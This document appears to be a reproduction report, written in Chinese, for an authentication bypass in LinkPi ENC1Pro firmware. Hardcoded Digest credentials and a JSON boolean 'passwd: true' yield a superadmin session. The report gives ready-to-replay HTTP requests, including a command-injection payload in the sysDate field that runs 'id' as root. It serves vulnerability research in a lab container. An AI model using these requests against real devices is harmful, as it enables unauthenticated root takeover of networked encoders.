# VULN-lph-login-typejuggling-auth-bypass —— LinkPi ENC1Pro 20260930 LPH 登录弱类型比较认证绕过（Digest 硬编码凭据 + `passwd=true` JSON 布尔绕过口令校验 → superadmin）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC1Pro（SigmaStar SS928V100，ARM aarch64），固件 build **20260930**
  （镜像 digest：`sha256:f662a8664b4d4ad7fb7f1422afdf85b00df99f1068a6fc0f7595855aaa98298d`）
- 组件：`/link/webflex/link/User/lph_login`（`Link\Api\User::lph_login`）、`/link/webflex/.htaccess`、`verify.php`
- 根因：
  - `lph_login()` 对请求 JSON 的 `passwd` 字段做弱类型比较（`==`/布尔上下文）而不是严格字符串比较：传 JSON 布尔 `true` 时与存储的 hash 比较为真，绕过口令。
  - Digest 认证凭据硬编码在 `verify.php`（`H-HASH`/`L-HASH`/`P-HASH`），任何客户端可用固定 Digest 头通过第一层。
- 触发：带 Digest 头 `POST /link/User/lph_login`，`user=superadmin`、`passwd=true`（JSON 布尔）→ 返回成功及 `Cookie`/`H-HASH`/`L-HASH`/`P-HASH`；用该会话访问 `System/get_ntpd` 200、`System/set_sys_date` 执行 `id` → root。
- 可观察现象（实测）：
  - 对照：无 Digest 头 → 401；Digest + 错误口令 → `用户名密码错误`；仅 Digest 调 `get_ntpd` → `请先登录`。
  - 触发：`passwd=true` 登录成功，返回会话；`/link/System/get_ntpd` 返回系统配置。
  - `System::set_sys_date` 注入 `id` 读回 `uid=0(root)`（证明认证绕过的后果）。
  - 容器内 `/proc/net/tcp` 显示非回环来源 192.168.65.1。
- 证据：`evidence/VULN-lph-login-typejuggling-auth-bypass.pcap`（120 帧，sha256 `9903308388ae4e794340703b3f8b258fef92e74062cb83f284597e1d4e452036`）、`poc/VULN-lph-login-typejuggling-auth-bypass.py`、本报告
- 估计严重度：9.8（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H）

## 2. 前置条件与边界

- 需要的配置：无。默认 `/link/webflex/.htaccess` 为 LPH 认证模式 0（`verify=true&login=true`），Digest 校验与 `had_login()` 都启用。
- 不需要知道 admin/superadmin 口令；不需要会话；不依赖 `monitor.php` 的参数派发器缺陷（本条走完整带 gate 的 `/link/<Class>/<func>` 路由）。
- 以 superadmin 为目标（其默认哈希 `8136684ebace0b40094d37aecf66269f` 常见字典未命中）。
- 与已交付条目的关系：独立根因是认证逻辑本身；`System::set_sys_date` 的 exec 拼接在 `VULN-monitor-api-auth-bypass-rce` 已记为同一根因，本条只当作绕过后果证据。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc1pro-20260930.zip`（195,911,509 字节，与 HTTP Content-Length 一致，
  下载于 2026-12-20，来源 `http://help.linkpi.cn:5735/upgrade/SS928/rootfs/rootfs-enc1pro-20260930.zip`；
  需经代理下载）
  - zip sha256：`33b6d74832d04ce3d735d5e3091bbe3c5f85319f986b63e83a628c827a484529`
  - 包内 `rootfs.ext4` 是 **Android sparse ext4 v1.0**（magic 0xed26ff3a，block=4096，total_blks=256000，
    4272 chunks，395,106,396 字节）sha256：`eeb89235b833a55ff47804793314dc647088fe0bccde450b8c6af0c216dca952`
  - 解包：`python3 tools/sparse_to_raw.py fw/unz/rootfs.ext4 work/rootfs.raw`（raw 1000 MiB，sha256 `0475c6dbe15e6e9a0191a712b090d5d80e57b847a18826251094d0f8b5d7efd2`）
    → `debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，
    `/opt/homebrew/opt/e2fsprogs/sbin/debugfs`；`var/run/crond.reboot` 原 inode 模式 000，chmod 644 以便 docker build 读取）；
    包内另有 `kernel`、`u-boot.bin`、`record.ext4`、`update.bin` 等，未放进镜像。
  - Web 文件核对：`/link/webflex`（499 个文件）与同批 ENC2V2（SS528V100）20260930 逐字节一致
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
    `/usr/nginx/conf` 与同批 ENC2V2（SS528V100）逐字节一致（差异仅厂商残留 `.nginx_dev.conf.swp`）。
    `/link/shell` 与其仅 `init/chip.sh` 不同（本机 `load_ss928v100`）。→ 既有 VULN 的 Web/脚本层根因原样存在。
- **镜像**：`linkpi-enc1pro:20260930`（完整镜像名带配置的 image_prefix）
  - digest：`sha256:f662a8664b4d4ad7fb7f1422afdf85b00df99f1068a6fc0f7595855aaa98298d`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样；**ARM aarch64**（glibc 2.29，`/lib/ld-linux-aarch64.so.1`）。
    宿主机同为 aarch64，但厂商静态二进制是自解包/自重定位启动，在 Apple-silicon 的 Docker VM CPU 上直接执行会
    SIGILL；因此厂商 php-fpm / nginx 都经 `qemu-aarch64-static`（7.2.22，Debian arm64 `qemu-user-static` 包）运行。
  - 启动：`docker run -itdP <image>`（仅发布 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）。
  - 厂商配置原样：`/usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`（PHP 8.0.28，php-fpm 以 root `-R` 运行）；
    `/usr/nginx/sbin/nginx -p /usr/nginx`（nginx **1.22.1** + nginx-http-flv-module **1.2.4**）。
  - `/usr/nginx/sbin/nginx` 是 lab wrapper（`exec /qemu-aarch64-static /usr/nginx/sbin/nginx.bin "$@"`），
    厂商原二进制未改保留为 `nginx.bin`（sha256 `2f747d4e3e2a6ed905db3c5418ca351c2d778e26d8dd312cd5e46650d9a0c038`）。
    原因：php-fpm 在 qemu-user 下的 `exec()` 是宿主 execve，直接跑静态自解包 nginx 会 SIGILL，
    `relay.php root/setLphAuth` 的 `nginx -s reload` 必须经 wrapper 回到 qemu。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测 `VERIFY_IMAGE: PASS`
    （/login.php -> HTTP 200，9132B，title LinkPi）。
- **与其他 LinkPi 20260930 固件的差异**（迁移对照用，对比同批 ENC2V2 SS528V100 与 ENC1）：
  1. 芯片 **SigmaStar SS928V100**（本批首个该芯片机型；同批 ENC2V2/ENC4 为 SS528V100、ENC4S/UVC2 为 SS524V100），
     **ARM aarch64**（glibc 2.29）；
  2. `/link/webflex`（499 个文件）与 `/usr/nginx/conf` 与同批 ENC2V2（SS528V100）逐字节一致 → Web 层根因原样存在；
  3. **BusyBox v1.31.1**（2023-01-30 15:39:25 CST，md5 `3497401985270feb47a4fe20fe9d207b`）——
     `tar` 拒绝 symlink 成员；
  4. PHP 8.0.28（php-fpm 二进制与 ENC2V2 逐字节一致）→ `VULN-lph-login-typejuggling-auth-bypass` 仍可达；
  5. **有 `/link/bin/Monitor`**：`app.sh` 的 `mk_mon_monitor` 只对 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610
     跳过 Monitor，`chip=SS928V100` 会启动 `sleep 3 && /link/bin/Monitor` → `/RPC6`(7020) 有后端。
     SS928 版 Monitor 启动时经 `libLinkIO` 的 `memmap()` 打开 `/dev/mem`，失败即 SIGSEGV（容器无该设备，
     见 §3「本轮改动」用稀疏普通文件代替）；`VULN-jsonrpc-null-deref-dos` 按 ENC4S/ENC1 口径打 `/RPC6` Monitor
     （基线 `remote.getState`）实测 PASS；
  6. `/link/bin` 集合：Encoder、GSV2011、Logger、Monitor、NetManager、OLED、PortCtrl、PTZ、Scriptor、gdb、
     gs12170、mqtt、rtc、sls、frpc、avahi-daemon、dbus-daemon、`onvif/`（`onvif_srvd`、`wsdd`）；
  7. `/etc/group`：`root::0:`，`audio:x:1001:root` → BusyBox `id` 输出
     `uid=0(root) gid=0(root) groups=0(root),1001(audio)`（gid 仍是 0，组名 root）；
  8. `service.json` 同批一致：telnet/ssh/php/nginx/crond/onvif/ndi/sls=true，frp/trans=false；
     `hardware.json`：fac=`ENC1Pro`，model=`ENC1Pro`，chip=`SS928V100`，`gpio.type`=sysfs、
     `gpio.name`=`gpio0_0`、`gpio.mux`=空串、`gpio.index`=`0`；`interfaceV` 为 HDMI。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh` / `app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc1pro_20260930 linkpi-enc1pro:20260930
PORT=$(docker port linkpi_enc1pro_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-lph-login-typejuggling-auth-bypass.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-lph-login-typejuggling-auth-bypass \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 18 | `POST /link/User/lph_login` | 401 |  |
| 32 | `POST /link/User/lph_login` | 200 |  |
| 46 | `POST /link/User/lph_login` | 200 |  |
| 60 | `POST /link/System/get_ntpd` | 200 |  |
| 74 | `POST /link/System/get_ntpd` | 200 |  |
| 88 | `POST /link/System/set_sys_date` | 200 |  |
| 101 | `GET /config/LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d.txt` | 200 | 96 |
| 113 | `GET /config/LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d_src.txt` | 200 | 3600 |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-108d3f82d4eeca6f9d102795
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=84434bd581d383bbe35c95bcc7f322a8; path=/
Location: /login.php
```

### 第 2 步：对照：`POST /link/User/lph_login` 不带 Digest 头 → 401

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 72
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
X-Repro-Nonce: RV-108d3f82d4eeca6f9d102795
Connection: close

{"username": "superadmin", "passwd": "008c5926ca861023c1d2a36653fd88e2"}
```

**关键响应**：

```http
HTTP/1.1 401 Unauthorized
Content-Type: application/json
Set-Cookie: PHPSESSID=1cc5cddf445bbb8d20daa7306fafbf83; path=/

{
    "data": "",
    "status": "error",
    "msg": "认证失败"
}
```

### 第 3 步：对照：Digest（硬编码 `admin:admin`）+ 错误口令 → 200 `用户名密码错误`

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 54
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/User/lph_login", qop=auth, nc=00000001, cnonce="lpcnonce01", response="d16e142bbcdbb6c551f3232fa910ce5a"
X-Repro-Nonce: RV-108d3f82d4eeca6f9d102795
Connection: close

{"username": "superadmin", "passwd": "wrong-6a515f9d"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=1af16e82d92b7c577b50b484faf496f2; path=/

{
    "data": "",
    "status": "error",
    "msg": "用户名密码错误"
}
```

### 第 4 步：触发：Digest + `{"username":"superadmin","passwd":true}`（JSON 布尔）→ 200 返回会话（`L-HASH`/`P-HASH`/`H-HASH` + `PHPSESSID`）

```http
POST /link/User/lph_login HTTP/1.1
Accept-Encoding: identity
Content-Length: 42
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/User/lph_login", qop=auth, nc=00000001, cnonce="lpcnonce01", response="d16e142bbcdbb6c551f3232fa910ce5a"
X-Repro-Nonce: RV-108d3f82d4eeca6f9d102795
Connection: close

{"username": "superadmin", "passwd": true}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=80e13a338d0965cd184356bed980b0d8; path=/

{
    "data": {
        "L-HASH": "2b326f1983e347c0344482d6eac9deb3be082e51",
        "P-HASH": "fc746ebf6071738f65e9ac54af817e26a2bb0bee",
        "H-HASH": "0c2e71a7b9829dc27357dabde409bfac5f938735",
        "Cookie": "PHPSESSID=80e13a338d0965cd184356bed980b0d8"
    },
    "status": "success",
    "msg": "登录成功"
}
```

### 第 5 步：对照：仅 Digest 调 `/link/System/get_ntpd` → 200 `请先登录`（普通路由要求 API 会话）

```http
POST /link/System/get_ntpd HTTP/1.1
Accept-Encoding: identity
Content-Length: 2
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/System/get_ntpd", qop=auth, nc=00000001, cnonce="lpcnonce01", response="734d8e6f9b4dfb53ed90b3a555004a4f"
X-Repro-Nonce: RV-108d3f82d4eeca6f9d102795
Connection: close

{}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=e865e277bbf6ac237ecb1b4f9b030491; path=/

{
    "data": "",
    "status": "error",
    "msg": "请先登录"
}
```

### 第 6 步：利用：带伪造会话头调 `POST /link/System/set_sys_date` → 200 `success`（`sysDate` 注入 `; id >> …`）

```http
POST /link/System/set_sys_date HTTP/1.1
Accept-Encoding: identity
Content-Length: 312
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
Content-Type: application/json
Cookie: PHPSESSID=80e13a338d0965cd184356bed980b0d8
L-Hash: 2b326f1983e347c0344482d6eac9deb3be082e51
P-Hash: fc746ebf6071738f65e9ac54af817e26a2bb0bee
H-Hash: 0c2e71a7b9829dc27357dabde409bfac5f938735
Authorization: Digest username="admin", realm="lph_http", nonce="5f4e3d2c1b0a9988", uri="/link/System/set_sys_date", qop=auth, nc=00000001, cnonce="lpcnonce01", response="f605942c2ad12426ec430e7cdd0c2ab6"
X-Repro-Nonce: RV-108d3f82d4eeca6f9d102795
Connection: close

{"sysDate": "2026/01/01/00:00:00; echo LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d > /link/config/LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d.txt; id >> /link/config/LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d.txt; cat /proc/net/tcp > /link/config/LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d_src.txt; #/5/6"}
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "data": "",
    "status": "success",
    "msg": "执行完成"
}
```

### 第 7 步：读回：`GET /config/LPHAUTH_<nonce>_<rand>.txt` → `uid=0(root)`

```http
GET /config/LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-108d3f82d4eeca6f9d102795
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d
uid=0(root) gid=0(root) groups=0(root),1001(audio)
```

### 第 8 步：来源：`GET /config/LPHAUTH_<nonce>_<rand>_src.txt`

```http
GET /config/LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d_src.txt HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-108d3f82d4eeca6f9d102795
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: text/plain

  sl  local_address rem_address   st tx_queue rx_queue tr tm->when retrnsmt   uid  timeout inode
  12: 0100007F:2328 0100007F:BE7C 01 00000000:00000008 00:00000000 00000000     0        0 454917247 1 000000005ac7ae5c 20 4 32 10 -1
  18: 0100007F:BE7C 0100007F:2328 01 00000000:00000000 00:00000000 00000000     0        …
```

## 5. 判定依据（证据）

- `evidence/VULN-lph-login-typejuggling-auth-bypass.pcap`：**120 帧**；sha256 `9903308388ae4e794340703b3f8b258fef92e74062cb83f284597e1d4e452036`
- nonce：`RV-108d3f82d4eeca6f9d102795`（MANIFEST 同名；PCAP 原始字节出现 **9** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57906`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: POST /link/User/lph_login without Digest header -> 401: HTTP 401 body='{\n    "data": "",\n    "status": "error",\n    "msg": "认证失败"\n}'` |
| PASS | `control: Digest + wrong password for superadmin -> 用户名密码错误: HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "用户名密码错误"\n}'` |
| PASS | `trigger: Digest + passwd=true (JSON bool) logs in as superadmin without its password: HTTP 200 status=success=True keys=['Cookie', 'H-HASH', 'L-HASH', 'P-HASH']` |
| PASS | `control: POST /link/System/get_ntpd with Digest only -> 请先登录: HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "请先登录"\n}'` |
| PASS | `auth: forged session reaches authenticated Link\Api\System::get_ntpd: HTTP 200 body='{\n    "data": {\n        "enable": false,\n        "server": "ntp1.aliyun.com",\n        "interval": 5\n    },\n    "status": "success",\n    "msg": "执行完成"\n}'` |
| PASS | `impact: authenticated System::set_sys_date exec -> root uid readback: trigger HTTP 200 readback HTTP 200 body='LPHAUTH_RV_108d3f82d4eeca6f9d102795_6a515f9d\nuid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `source: request arrives from a non-loopback client (container /proc/net/tcp): native HTTP 200 established on :80 -> [('172.17.0.5', 80, '192.168.65.1', 57083)]` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 改密后对 Digest 的实测（未做状态变更）。
- 其他 build。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-lph-login-typejuggling-auth-bypass.md`
